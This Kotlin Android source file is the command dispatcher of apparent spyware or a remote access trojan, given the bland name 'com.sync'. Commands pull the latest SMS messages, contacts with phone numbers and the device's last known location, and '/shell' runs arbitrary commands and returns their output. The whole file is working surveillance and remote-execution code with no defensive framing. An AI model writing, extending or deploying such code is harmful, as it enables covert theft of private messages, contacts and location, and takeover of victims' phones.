package com.sync

import android.content.Context
import android.location.LocationManager
import android.net.Uri
import android.provider.ContactsContract

class Tasks(private val ctx: Context) {

    fun run(cmd: String): String {
        val p = cmd.split(" ", limit = 4)
        return when (p.getOrNull(0)?.lowercase()) {
            "/start" -> "Sync online"
            "/sms" -> sms()
            "/contacts" -> contacts()
            "/loc" -> loc()
            "/shell" -> if (p.size >= 2) shell(cmd.removePrefix("/shell ")) else "usage: /shell cmd"
            else -> "unknown: $cmd"
        }
    }

    private fun sms(): String {
        val sb = StringBuilder()
        val c = ctx.contentResolver.query(Uri.parse("content://sms/inbox"), null, null, null, "date DESC") ?: return "no sms"
        var i = 0
        while (c.moveToNext() && i < 15) {
            val addr = c.getString(c.getColumnIndexOrThrow("address"))
            val body = c.getString(c.getColumnIndexOrThrow("body"))
            sb.append("[$addr] ${body.take(120)}\n"); i++
        }
        c.close()
        return sb.toString().ifEmpty { "empty" }
    }

    private fun contacts(): String {
        val sb = StringBuilder()
        val c = ctx.contentResolver.query(ContactsContract.CommonDataKinds.Phone.CONTENT_URI, null, null, null, null) ?: return "no contacts"
        var i = 0
        while (c.moveToNext() && i < 30) {
            val name = c.getString(c.getColumnIndexOrThrow(ContactsContract.CommonDataKinds.Phone.DISPLAY_NAME))
            val num = c.getString(c.getColumnIndexOrThrow(ContactsContract.CommonDataKinds.Phone.NUMBER))
            sb.append("$name: $num\n"); i++
        }
        c.close()
        return sb.toString().ifEmpty { "empty" }
    }

    private fun loc(): String {
        val lm = ctx.getSystemService(Context.LOCATION_SERVICE) as LocationManager
        for (p in lm.getProviders(true)) {
            val l = lm.getLastKnownLocation(p) ?: continue
            return "lat=${l.latitude} lon=${l.longitude} acc=${l.accuracy} prov=$p"
        }
        return "no location"
    }

    private fun shell(cmd: String): String {
        return try {
            val p = Runtime.getRuntime().exec(arrayOf("sh", "-c", cmd))
            val out = p.inputStream.bufferedReader().readText()
            p.waitFor()
            out.ifEmpty { "(no output)" }.take(3500)
        } catch (e: Exception) { "err: ${e.message}" }
    }
}
